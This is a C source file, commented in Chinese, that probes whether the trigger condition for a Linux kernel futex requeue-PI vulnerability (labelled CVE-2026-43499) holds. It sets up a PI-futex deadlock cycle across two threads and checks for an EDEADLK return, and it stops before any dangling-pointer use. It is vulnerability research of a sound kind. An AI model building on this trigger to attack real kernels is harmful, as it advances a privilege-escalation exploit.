/* ghost_req_probe.c —— 只验证 CVE-2026-43499 的触发前提是否成立
 *
 * 做三件事，别的什么都不做：
 *   1) 按 LTP/NebuSec 的拓扑摆三个 futex（waiter 持 f_pi_chain 并阻塞在
 *      WAIT_REQUEUE_PI(f_wait -> f_pi_target)，owner 持 f_pi_target 并阻塞在
 *      f_pi_chain 上 => 环 waiter -> f_pi_target -> owner -> f_pi_chain -> waiter）
 *   2) 调 FUTEX_CMP_REQUEUE_PI，打印返回值/errno（要 -1/EDEADLK）
 *   3) 打印 waiter 线程从 WAIT_REQUEUE_PI 返回的 返回值/errno
 *
 * 不调 sched_setattr，不做任何 PI 链再走，因此不会 deref 悬空指针。
 */
#define _GNU_SOURCE
#include <errno.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/syscall.h>

#include <linux/futex.h>

static uint32_t f_wait;
static uint32_t f_pi_target;
static uint32_t f_pi_chain;

static atomic_int waiter_ready;
static atomic_int owner_started;
static atomic_int waiter_entered;
static atomic_int owner_blocked;
static atomic_int waiter_ret;
static atomic_int waiter_errno;
static atomic_int owner_tid;
static atomic_int waiter_tid;

static long futex_op(uint32_t *uaddr, int op, uint32_t val,
                     const struct timespec *to, uint32_t *uaddr2, uint32_t val3) {
  return syscall(SYS_futex, uaddr, op, val, to, uaddr2, val3);
}

static int wait_state(int tid, char want, int timeout_ms) {
  char path[64], buf[256];
  if (tid <= 0) return 0;
  snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
  for (int i = 0; i < timeout_ms; i++) {
    FILE *f = fopen(path, "r");
    if (f) {
      if (fgets(buf, sizeof(buf) - 1, f)) { /* keep */ }
      fclose(f);
      char *rp = strchr(buf, ')');
      if (rp && rp[1] == ' ' && rp[2] == want) return 1;
    }
    usleep(1000);
  }
  return 0;
}

static void *waiter_thread(void *arg) {
  (void)arg;
  atomic_store(&waiter_tid, (int)syscall(SYS_gettid));

  /* 1) 先拿 f_pi_chain（值 0 -> 本线程 tid） */
  long r = futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  fprintf(stderr, "[probe] waiter LOCK_PI(chain) ret=%ld errno=%d (chain=%u)\n",
          r, errno, f_pi_chain);
  atomic_store(&waiter_ready, 1);

  while (!atomic_load(&owner_started)) usleep(500);

  /* 2) 阻塞在 f_wait 上，等待被 requeue 到 f_pi_target */
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  ts.tv_sec += 1;                     /* 短超时，保证探针结束 */
  atomic_store(&waiter_entered, 1);
  errno = 0;
  long w = futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &ts, &f_pi_target, 0);
  int we = errno;
  fprintf(stderr, "[probe] waiter WAIT_REQUEUE_PI ret=%ld errno=%d\n", w, we);
  atomic_store(&waiter_ret, (int)w);
  atomic_store(&waiter_errno, we);

  futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  for (;;) sleep(1);
  return NULL;
}

static void *owner_thread(void *arg) {
  (void)arg;
  atomic_store(&owner_tid, (int)syscall(SYS_gettid));

  /* 1) 持有 f_pi_target */
  long r = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  fprintf(stderr, "[probe] owner LOCK_PI(target) ret=%ld errno=%d (target=%u)\n",
          r, errno, f_pi_target);

  while (!atomic_load(&waiter_ready)) usleep(500);
  atomic_store(&owner_started, 1);

  /* 2) 阻塞在 f_pi_chain（waiter 持有）=> 闭环 */
  atomic_store(&owner_blocked, 1);
  errno = 0;
  long r2 = futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  fprintf(stderr, "[probe] owner LOCK_PI(chain) ret=%ld errno=%d\n", r2, errno);
  for (;;) sleep(1);
  return NULL;
}

int main(void) {
  pthread_t wt, ot;
  setvbuf(stderr, NULL, _IONBF, 0);

  if (pthread_create(&wt, NULL, waiter_thread, NULL)) { perror("pthread"); return 2; }
  if (pthread_create(&ot, NULL, owner_thread, NULL)) { perror("pthread"); return 2; }

  while (!atomic_load(&waiter_entered) || !atomic_load(&owner_blocked)) usleep(1000);

  int otid = atomic_load(&owner_tid), wtid = atomic_load(&waiter_tid);
  int o_s = wait_state(otid, 'S', 5000);
  int w_s = wait_state(wtid, 'S', 5000);
  fprintf(stderr, "[probe] gate: owner=%d(%d) waiter=%d(%d) uaddr1=%u uaddr2=%u\n",
          otid, o_s, wtid, w_s, f_wait, f_pi_target);

  errno = 0;
  /* FUTEX_CMP_REQUEUE_PI: val=nr_wake=1, val2(timeout slot)=nr_requeue=1,
   *                        uaddr2=f_pi_target, val3=cmpval=0 */
  long r = futex_op(&f_wait, FUTEX_CMP_REQUEUE_PI, 1, (const struct timespec *)1,
                    &f_pi_target, 0);
  int e = errno;
  fprintf(stderr, "[probe] CMP_REQUEUE_PI ret=%ld errno=%d (%s)  f_wait=%u f_pi_target=%u\n",
          r, e, strerror(e), f_wait, f_pi_target);

  /* 让 waiter 的超时路径跑完，打印它自己的返回值 */
  usleep(1500000);
  fprintf(stderr, "[probe] waiter ret=%d errno=%d ; verdict=%s\n",
          atomic_load(&waiter_ret), atomic_load(&waiter_errno),
          (r == -1 && e == EDEADLK) ? "TRIGGER-OK(EDEADLK)" : "TRIGGER-FAIL");

  _exit((r == -1 && e == EDEADLK) ? 0 : 1);
}
